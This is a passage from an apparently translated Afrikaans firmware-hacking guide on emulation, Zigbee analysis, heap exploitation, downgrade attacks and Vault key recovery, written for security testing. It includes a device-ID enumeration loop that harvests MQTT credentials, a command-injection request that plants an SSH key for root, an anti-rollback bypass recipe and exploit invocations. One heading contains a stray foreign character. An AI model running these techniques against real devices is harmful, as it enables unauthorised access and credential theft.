  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Tel voorspelbare toestel-ID’s op (op groot skaal, met magtiging)

- Baie ekosisteme bevat grepe vir die verskaffer se OUI/produk/tipe, gevolg deur ’n opeenvolgende agtervoegsel.
- Jy kan kandidaat-ID’s deurloop, tokens aflei en konfigurasies programmaties ophaal:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Notas
- Verkry altyd uitdruklike magtiging voordat jy probeer om op groot skaal te tel.
- Verkies emulasie of statiese ontleding om geheime te herwin sonder om teikenhardeware te verander, waar moontlik.


Die emulering van fermware maak **dinamiese ontleding** van óf ’n toestel se werking óf ’n individuele program moontlik. Hierdie benadering kan uitdagings met hardeware- of argitektuurafhanklikhede oplewer, maar die oordrag van die wortellêerstelsel of spesifieke binaries na ’n toestel met ’n ooreenstemmende argitektuur en bytevolgorde, soos ’n Raspberry Pi, of na ’n voorafgeboude virtuele masjien, kan verdere toetsing vergemaklik.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Emulering van individuele binaries

Wanneer enkele programme ondersoek word, is dit noodsaaklik om die program se bytevolgorde en SVE-argitektuur te bepaal.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Voorbeeld met MIPS-argitektuur

Om ’n MIPS-argitektuurbinary te emuleer, kan die volgende opdrag gebruik word:

```bash
file ./squashfs-root/bin/busybox
```

En om die nodige emulasienutsgoed te installeer:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

Vir MIPS (groot-endian) word `qemu-mips` gebruik, en vir klein-endian-binaries is `qemu-mipsel` die geskikte keuse.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>ARM-argite 수 emulering

Vir ARM-binaries is die proses soortgelyk, met die `qemu-arm`-emuleerder wat vir emulering gebruik word.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Emulering van die volledige stelsel

Nutsgoed soos [Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) en ander maak volledige fermware-emulering moontlik, outomatiseer die proses en help met dinamiese ontleding.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Herbou van gesplete en geverifieerde wortellêerstelsels vir emulering

As ’n SquashFS-superblok leesbaar is, maar die inode-, gids- of fragmenttabel-offsets onmoontlik lyk, moet jy nie dadelik `unsquashfs` regmaak nie. Ontleed die vroeë selflaaibinary en reproduseer die bloktoestelgrafiek wat dit skep: ingebedde stelsels kan ’n nominale wortelpartisie blootstel, maar die werklike lêerstelsel bou met ’n `dm-linear`-kartering wat sektore byvoeg wat van ’n ander partisie geleen is. Toetse wat slegs die superblok nagaan, kan slaag selfs wanneer elke latere metadatablok verskuif is.<sup>[[11]](#references)</sup>

Behou die firmware se rekenkunde presies. Bepaal veral of lengtes in grepe, 512-grepssektore of 4 KiB-bladsye aangedui word; herhaal verskuiwings en afkapping in hul oorspronklike volgorde; en neem bankafhanklike stertstreke in A/B-uitlegte in ag. Byvoorbeeld, `(partition_bytes >> 12) << 3` kap eers af tot ’n 4 KiB-grens en druk die resultaat eers daarna as 512-grepssektore uit; om dit met `partition_bytes // 512` te vervang, kan die aangehegte omvang met ’n paar kilogrepe verskuif en alle daaropvolgende SquashFS-tabelle beskadig.<sup>[[11]](#references)</sup>

’n Nuttige valideringswerkvloei is:<sup>[[11]](#references)</sup>

1. Herwin elke `dm-linear`-segment se brontoestel, beginsektor en lengte uit die verifier-/init-binêre lêer.
2. Voeg die omvange saam of karteer hulle sonder om hul belyningssemantiek te verander.
3. As onttrekking steeds misluk, soek slegs in ’n klein venster rondom die voorspelde grens en vereis verskeie opeenvolgende geldige metadat struktuur, eerder as om net ’n aanneemlike superblok te aanvaar.
4. Voer ’n onveranderde `unsquashfs` op die gerekonstrueerde beeld uit; suksesvolle deurloop van alle gidse en fragmente is sterker bewys as `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Vervanging van dm-verity deur die ontleder beheer

Wanneer die ontleder die QEMU-kern, initramfs en virtuele skywe beheer, kan ’n gewysigde wortelstelsel begin word deur die verkoper se verifikasie-PID 1 met ’n klein, staties gekoppelde init te vervang. Dit is ’n **laboratoriumvervanging van die opstartketting**, nie ’n verbreking van dm-verity, sy RSA-handtekening, Secure Boot of ’n TPM-verseëlde sleutel nie.<sup>[[11]](#references)</sup>

Die vervangende init behoort die operasionele dele van die oorspronklike opstartpad na te boots: monteer `devtmpfs`, roep `setsid()` aan, koppel `/dev/console` aan lêerbeskrywers 0–2, monteer `/proc` en `/sys`, wag vir die verskafte bloktoestel, monteer die geredigeerde wortelstelsel as leesalleen, ontkoppel die ouwortel se pseudo-lêerstelsels, verskuif die nuwe aankoppelpunt na `/`, `chroot` en voer die firmware se oorspronklike `/sbin/init` met `execve()` uit. Deur `/dev`, `/proc` en `/sys` **voor** `MS_MOVE` te ontkoppel, voorkom jy dat aankoppelpunte wat aan die nuwe wortelstelsel behoort, per ongeluk ontkoppel word.<sup>[[11]](#references)</sup>

Hou veranderlike toesteltoestand apart van die gewysigde onveranderlike wortelstelsel. ’n qcow2-oorlaag kan die oorspronklike skyf se LVM-toestand bewaar terwyl ’n tweede, leesalleen virtio-skyf die geredigeerde SquashFS verskaf:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Ontfouting van beeldtoestand vanlyn

Ondersoek volgehoue toestand buite die gas wanneer stadige opstart, vernietigende opstartskripte of onbetroubare konsolelogboeke die fout verbloem. Moet nooit ’n oorlaag koppel wat deur ’n lopende VM gebruik word nie; stel dit met `qemu-nbd` beskikbaar, beperk LVM-ontdekking tot die bedoelde NBD-partisie en deaktiveer die volumegroep voordat jy dit ontkoppel.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Skryf vir herhaalbare foutisolering lêers met tydstempels as merkers na ’n stabiele, skryfbare volume en verifieer hulle vanlyn; `/dev/kmsg`, FIFOs en tydelike konsoles kan vals negatiewe oplewer weens koersbeperking of voortydige prosesbeëindiging. Vergelyk ook presiese koppelvlakke oor lae heen voordat jy onverwante kode verander: `uname -r` teenoor `/lib/modules/`, ext4-kenmerke op skyf teenoor kernkonfigurasie, en die Mesa-`libGL`-generasie teenoor die DRI-bestuurder-ABI en PCI-afgeleide bestuurdername. ’n Komponent kan bestaan en selfs `dlopen()` suksesvol uitvoer, maar steeds onbruikbaar wees omdat die verbruiker ’n ander ABI verwag.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Dinamiese ontleding in die praktyk

Op hierdie stadium word óf ’n werklike óf ’n geëmuleerde toestelomgewing vir ontleding gebruik. Dit is noodsaaklik om doptoegang tot die bedryfstelsel en lêerstelsel te behou. Emulasie boots hardeware-interaksies moontlik nie perfek na nie, wat soms ’n herbegin van die emulasie noodsaak. Die ontleding moet die lêerstelsel weer ondersoek, blootgestelde webblaaie en netwerkdienste ontgin, en kwesbaarhede in die selflaaiprogram verken. Firmware-integriteitstoetse is noodsaaklik om moontlike agterdeurkwesbaarhede te identifiseer.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Tegnieke vir looptydontleding

Looptydontleding behels interaksie met ’n proses of binêre lêer in sy bedryfsomgewing, met nutsmiddels soos gdb-multiarch, Frida en Ghidra om breekpunte te stel en kwesbaarhede deur fuzzing en ander tegnieke te identifiseer.

Vir ingebedde teikens sonder ’n volledige ontfouter, **kopieer ’n staties gekoppelde `gdbserver`** na die toestel en koppel op afstand daaraan:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Zigbee-/radiokopro­sessor-boodskapkartering

Op IoT-hubs word die RF-stapel dikwels tussen ’n **radio-MCU** en ’n Linux-gebruikerslandproses verdeel. ’n Nuttige werksvloei is om die roete te karteer:<sup>[[8]](#references)</sup>

1. **RF-raam** oor die lug
2. **ontleder aan die beheerderkant** op die radio-MCU
3. **seriële/UART-teks- of TLV-protokol** wat na Linux aangestuur word (byvoorbeeld `/dev/tty*`)
4. **toepassingsverspreider** in die hoofdemon
5. **protokolspesifieke hanteerder / toestandsmasjien**

Hierdie argitektuur skep twee teikens vir omgekeerde ontleding in plaas van een. As die beheerder binêre radiokrame na ’n teksprotokol soos `Group,Command,arg1,arg2,...` omskakel, herwin:

- Die **boodskapgroepe** en verspreidingstabelle
- Watter boodskappe van die **netwerk** kan kom, teenoor dié wat van die beheerder self kom
- Die presiese **diskriminasievelde wat spesifiek vir die vervaardiger is** (byvoorbeeld Zigbee se `manufacturer_code` en pasgemaakte `cluster_command`)
- Watter hanteerders slegs bereikbaar is tydens **paring**, ontdekking of fases vir firmware-/modelaflaaie

Vir Zigbee spesifiek, neem paringsverkeer op en kyk of die teiken steeds op die verstek-**skakelsleutel** `ZigBeeAlliance09` staatmaak. Indien wel, kan die afluistering van paringsverkeer die **netwerksleutel** blootlê. Zigbee 3.0-installasiekodes verminder hierdie blootstelling; let dus op of die getoetste toestel dit werklik afdwing.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Protokolhanteerders spesifiek vir vervaardigers en FSM-beheerde bereikbaarheid

Vervaardigerspesifieke Zigbee-/ZCL-opdragte is dikwels ’n beter teiken as gestandaardiseerde groepe, omdat hulle **pasgemaakte ontledingskode** en interne **FSM’s** voed waarvan die validering minder beproef is.<sup>[[8]](#references)</sup>

Praktiese werkvloei:

- Ontleed die opdragverspreider omgekeerd totdat jy die **hanteerder wat slegs vir die vervaardiger bedoel is**, vind.
- Herwin die tabelle vir **FSM-toestand**, **gebeurtenis**, **kontrole**, **aksie** en **volgende toestand** .
- Identifiseer **oorgangstoestande** wat outomaties voortgaan, en herprobeer-/foutvertakkings wat uiteindelik aanvaller-beheerde toestand terugstel of vrystel.
- Bevestig watter wettige protokoluitruilings nodig is om die daemon in die kwesbare toestand te plaas, eerder as om te aanvaar dat die foutiewe hanteerder altyd bereikbaar is.

Vir tydsberekeningsensitiewe protokolle kan pakketherhaling vanaf ’n Python-raamwerk te stadig wees. ’n Betroubaarder benadering is om ’n wettige toestel op regte hardeware (byvoorbeeld ’n **nRF52840**) met ’n vervaardigergraad-stapel na te boots, sodat jy die korrekte **endpunte**, **eienskappe** en ingebruiknemingstydsberekening kan blootlê.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Foutklas met gefragmenteerde aflaaie in ingebedde daemons

’n Herhalende firmware-foutklas kom voor in **aflaaie van gefragmenteerde blobs/modelle/konfigurasies**:<sup>[[8]](#references)</sup>

1. Die **eerste fragment** (`offset == 0`) stoor `ctx->total_size` en ken `malloc(total_size)` toe.
2. Latere fragmente valideer slegs die aanvaller-beheerde **plaaslike pakkie** -velde, soos `packet_total_size >= offset + chunk_len`.
3. Die kopie gebruik `memcpy(&ctx->buffer[offset], chunk, chunk_len)` sonder om dit teen die **oorspronklik toegekende grootte** na te gaan.

Dit stel ’n aanvaller in staat om die volgende te stuur:

- ’n Eerste geldige fragment met ’n **klein** verklaarde totale grootte om ’n klein heap-toewysing af te dwing.
- ’n Latere fragment met die **verwagte afset** , maar ’n groter `chunk_len`.
- ’n Vervalste plaaslike pakkiegrootte wat aan die nuwe kontroles voldoen, terwyl dit steeds die oorspronklik toegekende buffer oorloop.

Wanneer die kwesbare pad agter ingebruiknemingslogika lê, moet die uitbuiting genoeg **toestelnabootsing** insluit om die teiken in die verwagte modelaflaai- of blobaflaaitoestand te bring voordat die misvormde fragmente gestuur word.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Protokolgedrewe `free()`-snellers

In ingebedde daemons is die maklikste manier om heap-metadata-uitbuiting te aktiveer dikwels nie om “vir opruiming te wag” nie, maar om **die protokol se eie foutafhandeling af te dwing**:<sup>[[8]](#references)</sup>

- Stuur misvormde opvolgfragmente om die FSM na **herprobeer-** of **fouttoestande** te stuur.
- Oorskry die herprobeerdrempel sodat die daemon die **konteks terugstel** en die beskadigde buffer vrystel.
- Gebruik hierdie voorspelbare `free()` om primitiewe aan die kant van die geheuetoekenner te aktiveer voordat die proses om onverwante redes ineenstort.

Dit is veral nuttig teen **musl/uClibc/dlmalloc-agtige** geheuetoekenners in ingebedde Linux, waar die beskadiging van stuk-metadata unlink-/unbin-logika in ’n skryfprimitief kan omskep. ’n Stabiele patroon is om ’n **grootteveld** te beskadig om geheuetoekennernavigasie na **vals stukke wat binne die oorvol buffer geplaas is** te herlei, in plaas daarvan om werklike bin-aanwysers onmiddellik te beskadig en die proses te laat ineenstort.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Binêre uitbuiting en bewys-van-konsep

Die ontwikkeling van ’n PoC vir geïdentifiseerde kwesbaarhede vereis ’n grondige begrip van die teikenargitektuur en programmering in laervlaktale. Binêre looptydbeskermings in ingebedde stelsels is skaars, maar wanneer dit wel voorkom, kan tegnieke soos Return Oriented Programming (ROP) nodig wees.

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Notas oor uClibc-fastbin-uitbuiting (ingebedde Linux)

- **Fastbins + konsolidasie:** uClibc gebruik fastbins soortgelyk aan glibc. ’n Latere groot toewysing kan `__malloc_consolidate()` aktiveer; daarom moet enige vals stuk kontroles slaag (’n redelike grootte, `fd = 0`, en omliggende stukke wat as “in gebruik” beskou word).<sup>[[6]](#references)</sup>
- **Nie-PIE-binêre lêers onder ASLR:** as ASLR geaktiveer is, maar die hoofbinêre lêer **nie-PIE** is, is adresse in `.data/.bss` stabiel. Jy kan ’n gebied teiken wat reeds soos ’n geldige heap-chunk-kop lyk, sodat ’n fastbin-toekenning op ’n **funksiewysertabel** beland.
- **NUL wat die ontleder laat stop:** wanneer JSON ontleed word, kan ’n `\x00` in die loonvrag die ontleding stop, terwyl daaropvolgende grepe wat deur die aanvaller beheer word, vir ’n stapelspil/ROP-ketting behoue bly.
- **Shellcode via `/proc/self/mem`:** ’n ROP-ketting wat `open("/proc/self/mem")`, `lseek()` en `write()` aanroep, kan uitvoerbare shellcode in ’n bekende geheuekartering plaas en daarheen spring.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Voorbereide bedryfstelsels vir firmware-ontleding

Bedryfstelsels soos [AttifyOS](https://github.com/adi0x90/attifyos) en [EmbedOS](https://github.com/scriptingxss/EmbedOS) bied vooraf ingestelde omgewings vir firmware-sekuriteitstoetsing, toegerus met die nodige nutsprogramme.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Voorbereide bedryfstelsels om firmware te ontleed

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS is ’n verspreiding wat bedoel is om jou te help met sekuriteitsbeoordeling en penetrasietoetsing van Internet of Things (IoT)-toestelle. Dit bespaar jou baie tyd deur ’n vooraf ingestelde omgewing met al die nodige nutsprogramme te voorsien.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): ’n Bedryfstelsel vir ingebedde-sekuriteitstoetsing, gebaseer op Ubuntu 18.04 en vooraf gelaai met nutsprogramme vir firmware-sekuriteitstoetsing.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Firmware-terugrolaanvalle en onveilige opdateringsmeganismes

Selfs wanneer ’n verskaffer kriptografiese handtekeningkontroles vir firmwarebeelde implementeer, **word beskerming teen weergawe-terugrol (afgradering) dikwels weggelaat**. Wanneer die selflaai- of herstel-laaier slegs die handtekening met ’n ingebedde publieke sleutel verifieer, maar nie die *weergawe* (of ’n monotone teller) van die beeld wat geflits word, vergelyk nie, kan ’n aanvaller wettiglik ’n **ouer, kwesbare firmwarebeeld installeer wat steeds ’n geldige handtekening dra** en sodoende reggemaakte kwesbaarhede weer bekendstel.<sup>[[4]](#references)</sup>

Tipiese aanvalswerksvloei:

1. **Verkry ’n ouer ondertekende beeld**
   * Haal dit van die verskaffer se openbare aflaaipoortaal, CDN of ondersteuningswebwerf af.
   * Onttrek dit uit gepaardgaande mobiele-/rekenaartoepassings (bv. binne ’n Android-APK onder `assets/firmware/`).
   * Kry dit by derdeparty-bewaarplekke soos VirusTotal, internetargiewe, forums, ens.
2. **Laai die beeld op die toestel of bedien dit aan die toestel** via enige beskikbare opdateringskanaal:
   * Web-UI, mobieletoepassing-API, USB, TFTP, MQTT, ens.
   * Baie IoT-toestelle vir verbruikers bied *onbevestigde* HTTP(S)-eindpunte wat Base64-geënkodeerde firmware-lêers aanvaar, dit aan die bedienerkant dekodeer en herstel/opgradering aktiveer.
3. Ná die afgradering, buit ’n kwesbaarheid uit wat in die nuwer weergawe reggemaak is (byvoorbeeld ’n opdraginspuitingsfilter wat later bygevoeg is).
4. Flits opsioneel die nuutste beeld terug of deaktiveer opdaterings om opsporing te vermy sodra volharding verkry is.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Voorbeeld: Opdraginspuiting ná afgradering

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

In die kwesbare (afgegradeerde) firmware word die `md5`-parameter direk sonder ontsmetting by ’n dopopdrag gevoeg, wat die inspuiting van arbitrêre opdragte moontlik maak (hier – om SSH-sleutelgebaseerde worteltoegang te aktiveer). Latere fermwareweergawes het ’n basiese karakterfilter ingebring, maar omdat daar geen beskerming teen afgradering is nie, is die regstelling nutteloos.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Onttrek fermware uit mobiele programme

Baie verskaffers sluit volledige fermwarebeelde in hul metgesel-mobiele toepassings in sodat die toepassing die toestel via Bluetooth/Wi-Fi kan bywerk. Hierdie pakkette word gewoonlik ongeënkripteer in die APK/APEX gestoor onder paaie soos `assets/fw/` of `res/raw/`. Gereedskap soos `apktool`, `ghidra` of selfs gewone `unzip` laat jou toe om ondertekende beelde te onttrek sonder om aan die fisiese hardeware te raak.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Omseiling van opdateerder-alleen-terugdraaibeskerming in A/B-gleufontwerpe

Sommige verskaffers implementeer wel ’n anti-afgraderings**ratel**, maar slegs binne die *opdateerder* -logika (byvoorbeeld ’n UDS-roetine oor CAN, ’n herstelopdrag of ’n OTA-agent in gebruikersruimte). As die **selflaaiprogram** later slegs die beeld se handtekening/CRC nagaan en die partisietabel of gleufmetadata vertrou, kan terugrolbeskerming steeds omseil word.<sup>[[7]](#references)</sup>

Tipiese swak ontwerp:

- Fermwaremetadata bevat sowel ’n weergawenbeskrywing as ’n **sekuriteitsratel** / monotone teller.
- Die opdateerder vergelyk die beeld se ratelwaarde met ’n waarde wat in volgehoue berging gestoor is en verwerp ouer ondertekende beelde.
- Die selflaaiprogram ontleed **nie** daardie ratelwaarde nie en verifieer slegs die kopstuk, CRC en handtekening voordat dit die gekose gleuf selflaai.
- Gleufaktivering word afsonderlik in ’n partisietabel of per-gleuf-generasieteller gestoor en is **nie kriptografies gebind** aan die presiese fermwaredigest wat bekragtig is nie.

Dit skep ’n **valideer-een-beeld / selflaai-’n-ander-beeld** -primitief in dubbelgleufstelsels. As die aanvaller die opdateerder ’n huidige ondertekende beeld gleuf B as die volgende selflaaiteiken kan laat merk, en gleuf B later voor herlaai kan oorskryf, kan die selflaaiprogram steeds die afgegradeerde beeld selflaai omdat dit slegs die reeds vasgelegde gleufmetadata vertrou.

Algemene misbruikpatroon:

1. Laai ’n **huidige, ondertekende** fermwarebeeld na die passiewe gleuf op en voer die gewone bekragtigings-/oorskakelroetine uit sodat die uitleg daardie gleuf as die volgende aktiewe gleuf merk.
2. **Moenie nog herlaai nie**. Gaan binne dieselfde sessie weer na die gleufvoorbereidings-/uitveeroetine.
3. Misbruik verouderde selflaaitoestand- of gleufkeuselogika sodat die opdateerder **dieselfde fisiese gleuf** uitvee wat pas bevorder is.
4. Skryf ’n **ouer maar steeds ondertekende** fermwarebeeld na daardie gleuf.
5. Slaan die bekragtigingsroetine oor wat die ratel afdwing en herlaai direk.
6. Die selflaaiprogram kies die bevorderde gleuf, verifieer slegs die handtekening/integriteit en selflaai die ou beeld.

Dinge waarna jy moet let wanneer jy A/B-bywerkingimplementerings omkeer:

- Gleufkeuse wat afgelei word van **selflaaitydvlae** wat nie ná ’n suksesvolle oorskakeling verfris word nie.
- ’n `prepare_passive_slot()`-agtige roetine wat ’n gleuf uitvee op grond van verouderde toestand, eerder as die **huidige bevestigde uitleg**.
- ’n `part_write_layout()`-agtige funksie wat slegs ’n **generasieteller** / aktiewe vlag verhoog en nie die gevalideerde beeldhash stoor nie.
- Ratchet-kontroles wat in gebruikersruimte- of bywerkingskode geïmplementeer is, maar **nie** in ROM-/selflaaiprogram-/veilige-selflaaistappe nie.
- Uitvee- of herstelroetines wat die gleuf as selflaaibaar gemerk laat, selfs nadat die inhoud daarvan verwyder en herskryf is.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Kontrolelys vir die beoordeling van bywerkingslogika

* Is die vervoer/verifikasie van die *bywerkings-eindpunt* voldoende beskerm (TLS + verifikasie)?
* Vergelyk die toestel **weergawenommers** of ’n **monotoniese anti-terugrolteller** voordat dit flits?
* Word die beeld binne ’n veilige selflaaiketting geverifieer (bv. handtekeninge wat deur ROM-kode nagegaan word)?
* **Pas die selflaaiprogram dieselfde ratchet af** as die bywerkingsprogram, eerder as om slegs die handtekening/CRC na te gaan?
* Is die gleufaktiveringsmetadata **gekoppel aan die gevalideerde firmwaredigest/-weergawe**, of kan ’n gleuf ná bevordering gewysig word?
* Word die toestel gedwing om te herbegin nadat ’n gleufwisseling suksesvol is, of kan latere bywerkings-/uitveerroetines steeds in dieselfde sessie bereik word?
* Voer gebruikerslandkode bykomende gesonde-verstand-kontroles uit (bv. toegelate partisiekartering, modelnommer)?
* Hergebruik *gedeeltelike* of *rugsteun* -bywerkingsvloeie dieselfde valideringslogika?

> 💡  As enige van die bogenoemde ontbreek, is die platform waarskynlik kwesbaar vir terugrolaanvalle.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Kwesbare firmware om mee te oefen

Om te oefen om kwesbaarhede in firmware te ontdek, gebruik die volgende kwesbare firmwareprojekte as ’n beginpunt.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Die verdomde kwesbare roeteerder-firmwareprojek
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Vervloekte kwesbare ARM-roeteerder (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Azeria-laboratoriums VM 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Verdoemde kwesbare IoT-toestel (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Vergelyk ’n kwesbare IoT-beeld met sy reggestelde tweeling

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) verskaf sintetiese Yocto `qemuarm64`-beelde met een toestelprofiel en een kwesbaarheid per beeld, plus reggestelde tweelingbeelde vir vergelyking.<sup>[[16]](#references)</sup> Dit is laboratoriumbeelde, **nie fermware van ’n vervaardiger nie**: sommige gevalle wat van radio afgelei is, dra toepassingsrame oor MQTT of TCP oor eerder as om die radio na te boots.<sup>[[17]](#references)</sup> Gebruik hulle slegs in ’n geïsoleerde, weggooibare omgewing; moenie aangestuurde poorte aan onbetroubare netwerke blootstel nie.<sup>[[16]](#references)</sup>

Om ’n uitbuiting met regressietoetse te toets, bou een beeld en sy `-fixed`-tweeling, en selflaai hulle **een op ’n slag**, en stuur dieselfde invoer na elkeen.<sup>[[17]](#references)[[18]](#references)</sup> Die vaste tweeling behou die toestel en diens, maar verwyder die geteikende kwesbaarheid.<sup>[[18]](#references)</sup> `--only-fixed` kies slegs reggestelde beelde, en `--firmware` beperk die bou tot ’n presiese ID.<sup>[[19]](#references)</sup> Docker Compose bou die Yocto-beeld; om op die gasheer te selflaai, is QEMU en `zstd` nodig, of `scripts/run-qemu-docker.sh` op ’n Linux Docker-gasheer.<sup>[[16]](#references)</sup>

Vergelyk byvoorbeeld, vanuit die wortel van die maatstafbewaarplek, die slimprop se MQTT-instandhoudingsgeval van [opdrag-inspuiting](../../pentesting-web/command-injection.md).<sup>[[17]](#references)</sup> Selflaai die kwesbare beeld in een terminaal, en laat loop dan die kliënt in ’n ander; stop QEMU voordat jy die vaste beeld selflaai en herhaal dieselfde kliëntversoek.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Die kliënt gebruik die MQTT-poort `1883` wat na die gasheer aangestuur word; die kwesbare antwoord bevat `uid=0(root)`, terwyl die vaste beeld nie die ingespuitte `id` behoort uit te voer nie.<sup>[[17]](#references)[[18]](#references)</sup> Dit toets die uitbuitingsein, nie net ’n statiese bevinding nie.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Vir ander beeld-ID’s en protokolspesifieke toetskliënte, gebruik die maatstaf se toestelvraggids. Die sintetiese PLC-geval stuur gas-Modbus/TCP `502` aan na gasheer `1502`; die [Modbus](../../network-services-pentesting/pentesting-modbus.md)- en [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md)-bladsye dek die onderliggende protokolle.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Herwinning van firmware-dekripsiesleutels uit ingebedde KMS-/Vault-toestand

Wanneer ’n bywerkingsbeeld klein metadata in gewone teks met ’n groot blob met hoë entropie meng, doen eers houertriage voordat jy enigiets met brute force probeer:<sup>[[1]](#references)</sup>

- Stort opskrifte, afsets en reëlgrense met `hexdump`, `xxd`, `strings -tx`, `base64 -d` en `binwalk -E`.
- `Salted__` dui gewoonlik op die OpenSSL-`enc`-formaat: die volgende 8 grepe is die sout en die oorblywende grepe is syferteks.
- ’n Base64-veld wat na presies `256` grepe dekodeer, is ’n sterk aanduiding dat jy na ’n RSA-2048-syferteks kyk wat ’n ewekansige firmwarewagwoord/sessiesleutel omhul.
- Afsonderlike PGP-materiaal in dieselfde lêer beskerm dikwels net die egtheid; moenie aanvaar dat dit die vertroulikheidsmeganisme is nie.

As statiese sleutelsoektogte (`grep`, `strings`, PEM-/PGP-soektogte) misluk, keer eerder die **operasionele dekripteringspad** om as om net na private sleutels te soek:

- Dekompileer die opdaterings-/bestuursprogram en volg wie die geënkripteerde blob lees, watter helper/API dit ontomhul en die logiese sleutelnaam wat dit aanvra.
- Soek in die onttrekte wortellêerstelsel na KMS-toestand (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`), sowel as eenheidlêers en init-skripte.
- Behandel ongeënkripteerde `vault operator unseal ...`, herstelsleutels, selflaaitokens of plaaslike KMS-outo-ontseëlskripte as gelykstaande aan privatesleutelmateriaal.

As die toestel die oorspronklike Vault-binêre lêer en bergingagterkant insluit, is dit gewoonlik makliker om daardie omgewing weer uit te voer as om Vault se interne werking te herskep:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
